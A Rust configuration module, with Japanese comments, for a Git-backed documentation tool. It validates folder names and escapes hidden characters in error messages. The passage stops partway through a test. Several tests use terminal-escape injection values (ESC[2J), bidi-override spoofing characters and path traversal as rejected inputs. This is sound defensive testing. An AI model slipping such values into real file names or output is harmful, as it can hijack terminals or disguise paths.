//! 設定（OPEN_DECISIONS #5）。git config には置かず、TOML の設定ファイルに持つ。
//!
//! | ファイル | 中身 | git |
//! |---|---|---|
//! | `.docs-plus/config.toml` | チームで共通の値: 文書フォルダ、公開ブランチ | コミットする |
//! | `.docs-plus/config.local.toml` | 人ごとの値: 利用者名、検索の行動の記録を取らない設定 | 管理から外す |
//!
//! 同じ値が複数あるときは、コマンドの引数（`--repo` / `--docs-dir`）→ `config.local.toml` →
//! `config.toml` → 自動で決めた値、の順に優先する。2つのファイルは同じ形で書ける。
//!
//! ```toml
//! # .docs-plus/config.toml
//! [docs]
//! dirs = ["documents"]     # 今は先頭の1つだけを使う。将来は複数のフォルダを読む
//! public_branch = "main"   # 省略すると origin/HEAD が指すブランチ
//!
//! # .docs-plus/config.local.toml
//! [user]
//! name = "moto060314"      # 省略すると git の user.name
//! analytics = false        # 検索の行動の記録を取らない
//! ```

use std::path::{Path, PathBuf};

use serde::Deserialize;
use unicode_general_category::{GeneralCategory, get_general_category};

use crate::error::{Error, Result};
use crate::git::Git;
use crate::paths::{WINDOWS_INVALID_CHARS, is_dot_git_alias, is_windows_reserved_part};

/// チームで共通の設定ファイル（コミットする）。
pub const CONFIG_FILE: &str = ".docs-plus/config.toml";
/// 人ごとの設定ファイル（git の管理から外す）。
pub const LOCAL_CONFIG_FILE: &str = ".docs-plus/config.local.toml";
/// 文書フォルダを指定しないときに探す名前（この順）。OPEN_DECISIONS #11
pub const DEFAULT_DOCS_DIRS: [&str; 2] = ["documents", "Documents"];
/// docs+ が使う remote。
pub const REMOTE: &str = "origin";
/// 設定にも origin/HEAD にも無いときの公開ブランチ。
pub const DEFAULT_PUBLIC_BRANCH: &str = "main";

/// コマンドラインからの上書き。
#[derive(Debug, Clone, Default)]
pub struct Overrides {
    /// リポジトリ（省略するとカレントディレクトリを含むリポジトリ）
    pub repo: Option<PathBuf>,
    /// 文書フォルダ（リポジトリのルートからの相対パス）
    pub docs_dir: Option<String>,
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct FileConfig {
    #[serde(default)]
    docs: DocsSection,
    #[serde(default)]
    user: UserSection,
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct DocsSection {
    dirs: Option<Vec<String>>,
    public_branch: Option<String>,
}

#[derive(Debug, Default, Deserialize)]
#[serde(deny_unknown_fields)]
struct UserSection {
    name: Option<String>,
    analytics: Option<bool>,
}

impl FileConfig {
    /// `self`（優先する側）に無い値を `other` から補う。
    fn or(self, other: FileConfig) -> FileConfig {
        FileConfig {
            docs: DocsSection {
                dirs: self.docs.dirs.or(other.docs.dirs),
                public_branch: self.docs.public_branch.or(other.docs.public_branch),
            },
            user: UserSection {
                name: self.user.name.or(other.user.name),
                analytics: self.user.analytics.or(other.user.analytics),
            },
        }
    }
}

/// 読み込んだ設定。
#[derive(Debug, Clone)]
pub struct Config {
    pub git: Git,
    /// 使う文書フォルダ（リポジトリのルートからの相対パス。末尾の `/` なし。空ならリポジトリ全体）
    pub docs_dir: String,
    /// 設定された文書フォルダの全部（将来、複数のフォルダを読むため）
    pub docs_dirs: Vec<String>,
    /// 文書フォルダをどう決めたか（config / option / auto / default）
    pub docs_dir_source: &'static str,
    pub public_branch: String,
    /// 公開ブランチをどこから決めたか
    pub public_branch_from: PublicBranchFrom,
    /// ブランチの名前空間に使う利用者名
    pub user: String,
    /// 検索の行動を記録するか（`config.local.toml` の `[user] analytics = false` で止める）
    pub analytics: bool,
    /// 読み込んだ設定ファイル（共通・人ごとの順。無いものは入らない）
    pub config_files: Vec<PathBuf>,
}

/// 文書フォルダの値を検証して、前後の空白と `/` を除いた形にする。
/// リポジトリのルートからの相対パスであることに加え、Windows で使えない名前でないこと
/// （`< > : " | ? *`・制御文字を含まない・区切りが予約名でない・区切りが `.` か空白で終わらない）。
/// git for Windows はこうしたフォルダの中の文書を取り出せず、上付き数字の予約名のほかは書き込みも
/// 全部 `invalid path` で失敗する。設定はチームで共有するので、どの OS でも断る。
///
/// 次も断る。空の区切り、`.git` とその別名（書き込みの `edit_tree` が断るものと同じ範囲）、
/// 先頭の区切りが `.docs-plus`（docs+ 自身の置き場所）。`.` で始まる区切りは、`.github/docs` のように
/// 使われているので、これらを除いて断らない。
pub(crate) fn clean_dir(dir: &str) -> Result<String> {
    let trimmed = dir.trim();
    let d = trimmed.trim_matches('/').to_string();
    // エラーには設定した値と区切りを出すが、表示できない文字は `\u{1b}` のような見える形にする
    let shown = escape_hidden(dir);
    // `C:/docs`・`C:\docs` のようなドライブ名付きの絶対パスと、ドライブそのもの（`C:`）は、`:` を
    // 消せではなく相対パスにするよう伝える（Windows で絶対パスを渡したときの案内。下の文字の検証より
    // 先に、どの OS でも同じに見る）。末尾の `/` を落とす前の値で見る（`C:/` は `C:` になるので、
    // 落とした後では `C:` と見分けられない）。`C:docs` は `a:b` と同じく使えない文字の理由で断る
    let drive_absolute = matches!(
        trimmed.trim_start_matches('/').as_bytes(),
        [l, b':'] | [l, b':', b'/' | b'\\', ..] if l.is_ascii_alphabetic()
    );
    // `:` は Path に頼らず文字で見る。Windows では `a:b` を Path がドライブ名付きと読み、
    // `is_absolute` も偽になるので、下の相対パスの検証を通ってしまう
    if !drive_absolute && let Some(c) = d.chars().find(|c| WINDOWS_INVALID_CHARS.contains(c)) {
        return Err(Error::invalid(format!(
            "文書フォルダに Windows で使えない文字は使えません（`{c}`。< > : \" | ? * を含まない名前にしてください）: {shown}"
        )));
    }
    if drive_absolute
        || d.split('/').any(|seg| seg == ".." || seg == ".")
        || Path::new(&d).is_absolute()
        || d.contains('\\')
    {
        return Err(Error::invalid(format!(
            "文書フォルダはリポジトリのルートからの相対パスにしてください: {shown}"
        )));
    }
    if d.chars().any(char::is_control) {
        return Err(Error::invalid(format!(
            "文書フォルダに制御文字は使えません: {shown}"
        )));
    }
    // 空（リポジトリ全体）は区切りを持たないので、空の区切りとはみなさない
    if !d.is_empty() && d.split('/').any(str::is_empty) {
        return Err(Error::invalid(format!(
            "文書フォルダに `//` のような空のフォルダ名は使えません（`/` を 1 つにしてください）: {shown}"
        )));
    }
    // 入れ子の `docs/.docs-plus` は断らない。docs+ の記録の置き場所はリポジトリ直下の `.docs-plus` だけ
    if d.split('/')
        .next()
        .is_some_and(|first| first.eq_ignore_ascii_case(".docs-plus"))
    {
        return Err(Error::invalid(format!(
            "文書フォルダに docs+ 自身の置き場所 `.docs-plus` は使えません。名前を変えてください: {shown}"
        )));
    }
    for seg in d.split('/') {
        if is_dot_git_alias(seg) {
            return Err(Error::invalid(format!(
                "文書フォルダに git が `.git` の別名とみなす名前は使えません（`{seg}`。\
                 名前を変えてください）: {shown}",
                seg = escape_hidden(seg)
            )));
        }
        if is_windows_reserved_part(seg) {
            return Err(Error::invalid(format!(
                "文書フォルダに Windows の予約名は使えません（`{seg}`。CON・PRN・AUX・NUL・COM0〜COM9・LPT0〜LPT9・\
                 COM¹〜COM³・LPT¹〜LPT³・CONIN$・CONOUT$ は、大文字小文字や `.` より後ろに関係なく使えないので、名前を変えてください）: {shown}",
                seg = escape_hidden(seg)
            )));
        }
        if seg.ends_with(['.', ' ']) {
            return Err(Error::invalid(format!(
                "文書フォルダに `.` か空白で終わる名前は使えません（`{seg}`。Windows で使えないので、\
                 フォルダ名の最後の `.` と空白を取ってください）: {shown}",
                seg = escape_hidden(seg)
            )));
        }
    }
    Ok(d)
}

/// 表示できない文字を `\u{..}` の見える形にする。共有の設定に書いた ESC などで読み込んだ人の
/// 端末を操作させず、U+202E などで実際と違う値に見せないため、`clean_dir` がエラーに出す値と、
/// init が案内に出す公開ブランチの値に使う。
/// 対象は次のとおり。
/// - 結合文字（一般カテゴリが Mn・Me）はそのまま出す。濁点を分けた形（NFD）の日本語や異体字
///   セレクタなどを、断られた値として読めるようにするため
/// - 書式文字（Cf。文字の向きを変える文字・ゼロ幅の文字・ZWJ・タグ文字・ソフトハイフン・U+FEFF など）は
///   `char::escape_debug` に任せず `escape_unicode` で必ず `\u{..}` にする（Rust の版が変わっても、Cf を
///   必ず見える形にするため）
/// - `"`・`'`・`\` は、`C:\Users\…` を書いたとおりに読めるよう、そのまま出す（そのため、`\u{1b}` と
///   文字で書いた値と ESC を含む値は同じに見える。どちらも断る値なので、読みやすさを選んだ）
/// - それ以外は `char::escape_debug` と同じ（制御文字・全角空白・NBSP・私用領域・未割り当てなども
///   `\u{..}` になる）
pub(crate) fn escape_hidden(s: &str) -> String {
    s.chars()
        .map(|c| match get_general_category(c) {
            _ if matches!(c, '"' | '\'' | '\\') => c.to_string(),
            GeneralCategory::NonspacingMark | GeneralCategory::EnclosingMark => c.to_string(),
            GeneralCategory::Format => c.escape_unicode().to_string(),
            _ => c.escape_debug().to_string(),
        })
        .collect()
}

/// origin/HEAD が指すブランチ名（`origin/` を除く）。指す先の ref が無くても返す。無ければ None。
/// 指す先が消えたことを init が知らせるために、`origin_head_branch` と分けている。
pub(crate) fn origin_head_target(git: &Git) -> Option<String> {
    git.text(&[
        "symbolic-ref",
        "--short",
        &format!("refs/remotes/{REMOTE}/HEAD"),
    ])
    .ok()
    .and_then(|s| s.strip_prefix(&format!("{REMOTE}/")).map(str::to_string))
}

/// origin/HEAD が指すブランチ。指す先の `origin/<ブランチ>` が無い（GitHub で既定のブランチの名前を
/// 変えて `fetch --prune` したあとなど、origin/HEAD が残る）ときは None にする。
/// 消えた名前を公開ブランチにすると、どのコマンドも origin に無いブランチを探して止まる。
/// ただし消えた名前が既定の名前（`DEFAULT_PUBLIC_BRANCH`）と同じときは、既定にしても同じ名前になる。
/// その場合は init が、origin/HEAD を直す手順を案内する。
/// 設定ファイルに `public_branch` が無いときの自動判定（`Config::load` と init が使う）。
pub(crate) fn origin_head_branch(git: &Git) -> Option<String> {
    origin_head_target(git).filter(|b| {
        git.resolve_commit(&format!("refs/remotes/{REMOTE}/{b}"))
            .is_some()
    })
}

/// 公開ブランチをどこから決めたか。
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PublicBranchFrom {
    /// `.docs-plus/config.local.toml` の `[docs] public_branch`
    LocalConfig,
    /// `.docs-plus/config.toml` の `[docs] public_branch`
    SharedConfig,
    /// origin/HEAD が指すブランチ
    OriginHead,
    /// どれも無いので既定（main）
    Default,
}

/// 公開ブランチを決める: 人ごとの設定 → 共通の設定 → origin/HEAD → main。
/// 設定の値は前後の空白を除き、空なら無いものとして自動判定に進む（人ごとの値が空なら、共通の値があっても使わない）。
/// `Config::load` と init が使う。
pub(crate) fn resolve_public_branch(
    git: &Git,
    local: Option<&str>,
    shared: Option<&str>,
) -> (String, PublicBranchFrom) {
    let configured = match (local, shared) {
        (Some(b), _) => Some((b, PublicBranchFrom::LocalConfig)),
        (None, Some(b)) => Some((b, PublicBranchFrom::SharedConfig)),
        (None, None) => None,
    };
    if let Some((b, from)) = configured
        && !b.trim().is_empty()
    {
        return (b.trim().to_string(), from);
    }
    match origin_head_branch(git) {
        Some(b) => (b, PublicBranchFrom::OriginHead),
        None => (DEFAULT_PUBLIC_BRANCH.to_string(), PublicBranchFrom::Default),
    }
}

/// git のブランチ名として使える値か。`--branch` は `@{-1}` を前のブランチ名に展開するので、
/// 出力が元の値と同じことも見る。
/// 制御文字（一般カテゴリ Cc）は git の規則とは別に断る。git が断るのは 0x20 未満と 0x7f のバイトだけで、
/// C1 制御文字（U+0080〜U+009F。U+009B は C1 を解釈する端末で `ESC [` と同じ働きをする）は UTF-8 で
/// 0x80 以上のバイトになるので通り、status にそのまま出てしまう
pub(crate) fn is_valid_branch_name(git: &Git, name: &str) -> bool {
    !name.chars().any(char::is_control)
        && git
            .text(&["check-ref-format", "--branch", name])
            .is_ok_and(|expanded| expanded == name)
}

/// ローカルの公開ブランチの直下（無ければ作業ツリー）から `documents/` か `Documents/` を探す。
/// 設定ファイルに `dirs` が無いときの自動判定（`Config::load` と init が使う）。
pub(crate) fn detect_docs_dir(git: &Git, public_branch: &str) -> Option<String> {
    let names: Vec<String> = match git.resolve_commit(&format!("refs/heads/{public_branch}")) {
        Some(oid) => git.top_level_names(&oid).ok()?,
        None => std::fs::read_dir(git.root())
            .ok()?
            .filter_map(|e| e.ok()?.file_name().into_string().ok())
            .collect(),
    };
    DEFAULT_DOCS_DIRS
        .iter()
        .find(|d| names.iter().any(|n| n == *d))
        .map(|d| d.to_string())
}

fn read_file_config(path: &Path) -> Result<Option<FileConfig>> {
    let text = match std::fs::read_to_string(path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        // UTF-8 でない（UTF-16 で保存したなど）のは、TOML の構文エラーと同じく利用者が直せる誤り。
        // 権限が無いなど、中身と関係ない失敗だけを Internal にする。
        Err(e) if e.kind() == std::io::ErrorKind::InvalidData => {
            return Err(Error::invalid(format!(
                "{} を読めません（UTF-8 で保存してください）: {e}",
                path.display()
            )));
        }
        Err(e) => {
            return Err(Error::internal(format!(
                "{} を読めません: {e}",
                path.display()
            )));
        }
    };
    toml::from_str(&text)
        .map(Some)
        .map_err(|e| Error::invalid(format!("{} を読めません: {e}", path.display())))
}

impl Config {
    pub fn load(o: &Overrides) -> Result<Self> {
        let start = match &o.repo {
            Some(p) => p.clone(),
            None => std::env::current_dir()?,
        };
        let git = Git::discover(&start)?;
        let mut config_files = Vec::new();
        let mut read = |name: &str| -> Result<FileConfig> {
            let path = git.root().join(name);
            Ok(match read_file_config(&path)? {
                Some(f) => {
                    config_files.push(path);
                    f
                }
                None => FileConfig::default(),
            })
        };
        let shared = read(CONFIG_FILE)?;
        let local = read(LOCAL_CONFIG_FILE)?;
        // 人ごとの設定に `dirs` があればそちらを使う（`or` と同じ順）。断るときはどちらのファイルを
        // 直せばよいかを前に付ける。`--docs-dir` を渡しても設定の文書フォルダは全部使うので、ここで断る
        let dirs_file = if local.docs.dirs.is_some() {
            LOCAL_CONFIG_FILE
        } else {
            CONFIG_FILE
        };
        let (public_branch, public_branch_from) = resolve_public_branch(
            &git,
            local.docs.public_branch.as_deref(),
            shared.docs.public_branch.as_deref(),
        );
        // 設定の値はほかのコマンドが `refs/heads/<値>` にするので、ここで断る。
        // origin/HEAD から決めた値は git が返したものなので見ない
        let branch_file = match public_branch_from {
            PublicBranchFrom::LocalConfig => Some(LOCAL_CONFIG_FILE),
            PublicBranchFrom::SharedConfig => Some(CONFIG_FILE),
            PublicBranchFrom::OriginHead | PublicBranchFrom::Default => None,
        };
        if let Some(branch_file) = branch_file
            && !is_valid_branch_name(&git, &public_branch)
        {
            return Err(Error::invalid(format!(
                "リポジトリの {branch_file} の `[docs] public_branch`: ブランチ名として使えない値です。\
                 `git check-ref-format --branch <名前>` が通る名前にしてください: {}",
                escape_hidden(&public_branch)
            )));
        }
        let file = local.or(shared);

        let configured: Vec<String> = file
            .docs
            .dirs
            .unwrap_or_default()
            .iter()
            .map(|d| {
                clean_dir(d).map_err(|e| {
                    Error::new(
                        e.code,
                        format!("リポジトリの {dirs_file} の `[docs] dirs`: {}", e.message),
                    )
                })
            })
            .collect::<Result<_>>()?;

        let mut cfg = Self {
            docs_dir: String::new(),
            docs_dirs: configured.clone(),
            docs_dir_source: "default",
            public_branch,
            public_branch_from,
            user: file
                .user
                .name
                .map(|n| n.trim().to_string())
                .filter(|n| !n.is_empty())
                .or_else(|| git.config("user.name"))
                .unwrap_or_else(|| "unknown".to_string()),
            analytics: file.user.analytics.unwrap_or(true),
            config_files,
            git,
        };

        (cfg.docs_dir, cfg.docs_dir_source) = match (&o.docs_dir, configured.first()) {
            (Some(d), _) => (clean_dir(d)?, "option"),
            (None, Some(d)) => (d.clone(), "config"),
            (None, None) => match detect_docs_dir(&cfg.git, &cfg.public_branch) {
                Some(d) => (d, "auto"),
                None => (DEFAULT_DOCS_DIRS[0].to_string(), "default"),
            },
        };
        if cfg.docs_dirs.is_empty() {
            cfg.docs_dirs.push(cfg.docs_dir.clone());
        }
        Ok(cfg)
    }

    /// 読み書きの基準のコミット: ローカルの公開ブランチ（`refs/heads/<公開ブランチ>`。OPEN_DECISIONS #20）。
    /// origin が先に進んでいることは status で伝え、`sync` で進める。
    /// 返り値は（ref の名前, コミットの OID）。無ければ None。
    pub fn read_ref(&self) -> Option<(String, String)> {
        let local = self.local_public_ref();
        self.git.resolve_commit(&local).map(|oid| (local, oid))
    }

    /// 画面を開く前に、読み取り対象に文書フォルダがあることを確かめる。
    pub fn ensure_docs_dir(&self) -> Result<()> {
        if self.docs_dir.is_empty() {
            return Ok(());
        }
        let exists = match self.read_ref() {
            Some((_, commit)) => self
                .git
                .text(&["cat-file", "-t", &format!("{commit}:{}", self.docs_dir)])
                .is_ok_and(|kind| kind == "tree"),
            None => self.git.root().join(&self.docs_dir).is_dir(),
        };
        if exists {
            return Ok(());
        }
        Err(Error::invalid(format!(
            "文書フォルダ「{}」が見つかりません。対象のリポジトリや設定を確認してください。",
            self.docs_dir
        )))
    }

    /// ローカルの公開ブランチの ref（`refs/heads/<公開ブランチ>`）。
    pub fn local_public_ref(&self) -> String {
        format!("refs/heads/{}", self.public_branch)
    }

    /// origin の公開ブランチの ref（`refs/remotes/origin/<公開ブランチ>`）。
    pub fn origin_public_ref(&self) -> String {
        format!("refs/remotes/{REMOTE}/{}", self.public_branch)
    }

    /// 文書 ID（文書フォルダからの相対パス）をリポジトリのルートからのパスにする。
    pub fn repo_path(&self, doc: &str) -> String {
        if self.docs_dir.is_empty() {
            doc.to_string()
        } else {
            format!("{}/{doc}", self.docs_dir)
        }
    }

    /// リポジトリのルートからのパスを文書 ID にする。文書フォルダの外なら None。
    pub fn doc_id<'a>(&self, repo_path: &'a str) -> Option<&'a str> {
        if self.docs_dir.is_empty() {
            return Some(repo_path);
        }
        repo_path
            .strip_prefix(self.docs_dir.as_str())
            .and_then(|r| r.strip_prefix('/'))
    }

    /// 状態 DB などを置くフォルダ（`.git/docs-plus`）。clone ごとに持ち、リポジトリには入らない。
    pub fn state_dir(&self) -> Result<PathBuf> {
        Ok(self.git.common_dir()?.join("docs-plus"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::git::testutil::{TestRepo, git};

    fn load(repo: &TestRepo, docs_dir: Option<&str>) -> Config {
        Config::load(&Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: docs_dir.map(str::to_string),
        })
        .unwrap()
    }

    #[test]
    fn public_branch_reports_where_it_came_from() {
        let repo = TestRepo::new();
        let from = |repo: &TestRepo| {
            let c = load(repo, None);
            (c.public_branch, c.public_branch_from)
        };
        let write = |name: &str, text: &str| {
            let p = repo.clone.join(name);
            std::fs::create_dir_all(p.parent().unwrap()).unwrap();
            std::fs::write(p, text).unwrap();
        };
        assert_eq!(from(&repo), ("main".into(), PublicBranchFrom::OriginHead));
        git(&repo.clone, &["remote", "set-head", "origin", "-d"]);
        assert_eq!(from(&repo), ("main".into(), PublicBranchFrom::Default));
        write(CONFIG_FILE, "[docs]\npublic_branch = \" shared \"\n");
        assert_eq!(
            from(&repo),
            ("shared".into(), PublicBranchFrom::SharedConfig)
        );
        write(LOCAL_CONFIG_FILE, "[docs]\npublic_branch = \"mine\"\n");
        assert_eq!(from(&repo), ("mine".into(), PublicBranchFrom::LocalConfig));
        // 人ごとの値が空なら、共通の値があっても使わず自動判定に進む
        write(LOCAL_CONFIG_FILE, "[docs]\npublic_branch = \" \"\n");
        assert_eq!(from(&repo), ("main".into(), PublicBranchFrom::Default));
    }

    #[test]
    fn origin_head_pointing_to_a_missing_branch_is_not_the_public_branch() {
        let repo = TestRepo::new();
        let from = |repo: &TestRepo| {
            let c = load(repo, None);
            (c.public_branch, c.public_branch_from)
        };
        // GitHub で既定のブランチ master を消して（名前を変えて）fetch --prune したあとの origin/HEAD
        git(
            &repo.clone,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/master",
            ],
        );
        assert_eq!(from(&repo), ("main".into(), PublicBranchFrom::Default));
        // 指す先があれば、今までどおり origin/HEAD に従う
        git(&repo.clone, &["push", "-q", "origin", "HEAD:trunk"]);
        git(&repo.clone, &["remote", "set-head", "origin", "trunk"]);
        assert_eq!(from(&repo), ("trunk".into(), PublicBranchFrom::OriginHead));
        // 設定の値は、origin/HEAD が古くても使う
        std::fs::create_dir_all(repo.clone.join(".docs-plus")).unwrap();
        std::fs::write(
            repo.clone.join(CONFIG_FILE),
            "[docs]\npublic_branch = \"shared\"\n",
        )
        .unwrap();
        git(
            &repo.clone,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/master",
            ],
        );
        assert_eq!(
            from(&repo),
            ("shared".into(), PublicBranchFrom::SharedConfig)
        );
    }

    /// 全文字で、`escape_hidden` と `char::escape_debug` の違いが 2 種類だけ（結合文字 Mn・Me をそのまま
    /// 出す・Cf を必ず `\u{..}` にする）で、引用符とバックスラッシュはそのまま出すことを確かめる
    #[test]
    fn escape_hidden_differs_from_escape_debug_only_for_combining_and_format_chars() {
        let mut combining = 0;
        for c in (0..=0x10FFFF).filter_map(char::from_u32) {
            let out = escape_hidden(&c.to_string());
            let debug = c.escape_debug().to_string();
            let raw = c.to_string();
            let category = get_general_category(c);
            if matches!(c, '"' | '\'' | '\\') {
                assert_eq!(out, raw, "{c:?}");
            } else if out == debug {
                // `char::escape_debug` と同じ。そのまま出す文字に、Cf も結合文字も無い
                assert!(
                    debug != raw
                        || !matches!(
                            category,
                            GeneralCategory::Format
                                | GeneralCategory::NonspacingMark
                                | GeneralCategory::EnclosingMark
                        )
                        || c.is_ascii(),
                    "{c:?}"
                );
            } else if out == raw {
                // 標準が `\u{..}` にするのにそのまま出す文字は、結合文字（Mn・Me）だけ
                assert!(debug.starts_with("\\u{"), "{c:?}");
                assert!(
                    matches!(
                        category,
                        GeneralCategory::NonspacingMark | GeneralCategory::EnclosingMark
                    ),
                    "{c:?}"
                );
                combining += 1;
            } else {
                // 標準がそのまま出す文字を `\u{..}` にするのは、Cf だけ（標準の版が変わって、標準が Cf を
                // そのまま出すようになっても、`\u{..}` にする）
                assert_eq!(debug, raw, "{c:?}");
                assert_eq!(out, c.escape_unicode().to_string(), "{c:?}");
                assert_eq!(category, GeneralCategory::Format, "{c:?}");
            }
            // Cf は必ず `\u{..}`、全角空白・NBSP・私用領域・未割り当ては標準と同じに `\u{..}`
            if category == GeneralCategory::Format {
                assert!(out.starts_with("\\u{"), "{c:?}");
            }
        }
        // 判定が空振りしていない
        assert!(combining > 1000, "{combining}");
        for c in [
            '\u{3000}', '\u{a0}', '\u{3164}', '\u{115f}', '\u{1160}', '\u{ffa0}', '\u{e000}',
            '\u{378}',
        ] {
            assert!(escape_hidden(&c.to_string()).starts_with("\\u{"), "{c:?}");
        }
    }

    #[test]
    fn detects_docs_dir_and_branch() {
        let repo = TestRepo::new();
        repo.commit_files(&[("Documents/a.md", "a")], "docs");
        let cfg = load(&repo, None);
        assert_eq!(cfg.docs_dir, "Documents");
        assert_eq!(cfg.docs_dir_source, "auto");
        assert_eq!(cfg.public_branch, "main");
        assert_eq!(cfg.user, "Test User");
        assert!(cfg.analytics);
        assert_eq!(cfg.read_ref().unwrap().0, "refs/heads/main");
        assert_eq!(cfg.repo_path("ops/a.md"), "Documents/ops/a.md");
        assert_eq!(cfg.doc_id("Documents/ops/a.md"), Some("ops/a.md"));
        assert_eq!(cfg.doc_id("src/a.md"), None);
        assert!(cfg.state_dir().unwrap().ends_with(".git/docs-plus"));
    }

    #[test]
    fn config_files_and_overrides() {
        let repo = TestRepo::new();
        repo.commit_files(
            &[(
                CONFIG_FILE,
                "[docs]\ndirs = [\"knowledge/\"]\npublic_branch = \"main\"\n[user]\nname = \"shared\"\n",
            )],
            "config",
        );
        // git config はもう読まない
        git(
            &repo.clone,
            &["config", "docs-plus.user", "from-git-config"],
        );
        let cfg = load(&repo, None);
        assert_eq!(cfg.docs_dir, "knowledge");
        assert_eq!(cfg.docs_dir_source, "config");
        assert_eq!(cfg.user, "shared");
        assert!(cfg.analytics);
        assert_eq!(cfg.config_files.len(), 1);

        // 人ごとの値は config.local.toml が config.toml より優先する
        std::fs::write(
            repo.clone.join(LOCAL_CONFIG_FILE),
            "[user]\nname = \"moto060314\"\nanalytics = false\n",
        )
        .unwrap();
        let cfg = load(&repo, None);
        assert_eq!(cfg.user, "moto060314");
        assert!(!cfg.analytics);
        assert_eq!(cfg.docs_dir, "knowledge");
        assert_eq!(cfg.config_files.len(), 2);

        // 引数が最優先
        let cfg = load(&repo, Some("other"));
        assert_eq!(cfg.docs_dir, "other");
        assert_eq!(cfg.docs_dir_source, "option");
    }

    #[test]
    fn rejects_bad_config() {
        let repo = TestRepo::new();
        repo.commit_files(&[(CONFIG_FILE, "[docs]\ndirz = []\n")], "bad");
        assert!(
            Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: None
            })
            .is_err()
        );
        let repo = TestRepo::new();
        assert!(
            Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: Some("../x".into())
            })
            .is_err()
        );
    }

    /// 文書フォルダが Windows で使えない名前なら、どの OS でも設定の読み込みで断る（Windows では
    /// 書き込みが git の `invalid path` で失敗し、main を取り出せなくもなる）。
    /// 弾くもの・通すものは、Windows 11・git 2.55.0.windows.5 の `git update-index` が
    /// 拒むか受け付けるかを確かめたもの。上付き数字（`COM¹` など）は index には入るが checkout で
    /// フォルダを作れないこと、`com10` は checkout で取り出せることも確かめた
    #[test]
    fn rejects_windows_invalid_docs_dir() {
        const RESERVED: &str = "Windows の予約名";
        const CHARS: &str = "Windows で使えない文字";
        const ENDS: &str = "`.` か空白で終わる";
        const CONTROL: &str = "制御文字";
        let bad = [
            ("con", RESERVED),
            ("CON", RESERVED),
            ("docs/aux", RESERVED),
            ("Nul.docs", RESERVED),
            ("com0", RESERVED),
            ("COM0", RESERVED),
            ("docs/lpt0", RESERVED),
            ("com0.v2", RESERVED),
            ("a/COM1/b", RESERVED),
            ("lpt0/", RESERVED),
            ("LPT9.x", RESERVED),
            ("con /docs", RESERVED),
            (" prn ", RESERVED),
            ("conin$", RESERVED),
            ("CONOUT$", RESERVED),
            ("docs/Conin$.x", RESERVED),
            // 上付き数字は git の index には入るが、Windows の checkout でフォルダを作れない
            ("COM\u{b9}", RESERVED),
            ("docs/LPT\u{b2}", RESERVED),
            ("com\u{b3}.x", RESERVED),
            ("a:b", CHARS),
            ("docs/C:/x", CHARS),
            ("C:docs", CHARS),
            ("docs/a<b", CHARS),
            ("a>b", CHARS),
            ("a\"b", CHARS),
            ("a|b", CHARS),
            ("a?b", CHARS),
            ("a*b", CHARS),
            ("docs.", ENDS),
            ("docs..", ENDS),
            ("docs /x", ENDS),
            ("a/b./", ENDS),
            ("do\u{1}cs", CONTROL),
            ("do\tcs", CONTROL),
            ("do\u{1b}[2Jcs", CONTROL),
            ("a:b\u{1b}[2J", CHARS),
            ("a:\u{202e}cod", CHARS),
            ("a:b\u{200b}", CHARS),
            ("a:b\u{2028}c", CHARS),
            ("a:b\u{2060}c\u{e0061}\u{ad}", CHARS),
            ("a:b\u{200d}\u{feff}c", CHARS),
            ("a:b\u{3164}", CHARS),
            ("a:b\u{a0}", CHARS),
            ("a:b\u{e000}", CHARS),
            ("設計/カ\u{3099}イト\u{3099}.", ENDS),
            ("a:メモ\u{fe0f}", CHARS),
            ("con.\u{202e}x", RESERVED),
            ("a\u{202e}b./x", ENDS),
        ];
        for (dir, why) in bad {
            // config.toml の dirs（先頭でなくても断る）
            let repo = TestRepo::new();
            let shared = repo.clone.join(CONFIG_FILE);
            std::fs::create_dir_all(shared.parent().unwrap()).unwrap();
            std::fs::write(
                &shared,
                format!(
                    "[docs]\ndirs = [\"documents\", {}]\n",
                    toml::Value::from(dir)
                ),
            )
            .unwrap();
            let e = Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: None,
            })
            .unwrap_err();
            assert_eq!(e.code, crate::error::Code::InvalidArgument, "{dir:?}: {e}");
            assert!(e.message.contains(why), "{dir:?}: {e}");
            // どのファイルを直せばよいか分かるように、設定ファイルの名前を前に付ける
            assert!(
                e.message
                    .starts_with(&format!("リポジトリの {CONFIG_FILE} の `[docs] dirs`: ")),
                "{dir:?}: {e}"
            );
            // 値と区切りは、制御文字・文字の向きを変える文字・ゼロ幅の文字・行区切りなどの
            // 表示できない文字を見える形にして出す（設定に書いた ESC などで端末を操作させない・
            // 実際と違う値に見せない）
            const HIDDEN: [(char, &str); 14] = [
                ('\u{1}', "\\u{1}"),
                ('\t', "\\t"),
                ('\u{1b}', "\\u{1b}"),
                ('\u{202e}', "\\u{202e}"),
                ('\u{200b}', "\\u{200b}"),
                ('\u{2028}', "\\u{2028}"),
                ('\u{2060}', "\\u{2060}"),
                ('\u{e0061}', "\\u{e0061}"),
                ('\u{ad}', "\\u{ad}"),
                ('\u{200d}', "\\u{200d}"),
                ('\u{feff}', "\\u{feff}"),
                ('\u{3164}', "\\u{3164}"),
                ('\u{a0}', "\\u{a0}"),
                ('\u{e000}', "\\u{e000}"),
            ];
            assert!(
                !e.message.contains(|c| HIDDEN.iter().any(|(h, _)| *h == c)),
                "{dir:?}: {e:?}"
            );
            let shown = HIDDEN
                .iter()
                .fold(dir.to_string(), |s, (h, esc)| s.replace(*h, esc));
            assert!(e.message.ends_with(&format!(": {shown}")), "{dir:?}: {e}");

            // --docs-dir
            let repo = TestRepo::new();
            let e = Config::load(&Overrides {
                repo: Some(repo.clone.clone()),
                docs_dir: Some(dir.into()),
            })
            .unwrap_err();
            assert_eq!(e.code, crate::error::Code::InvalidArgument, "{dir:?}: {e}");
            assert!(e.message.contains(why), "{dir:?}: {e}");
            // 引数の値なので、設定ファイルの名前は付けない
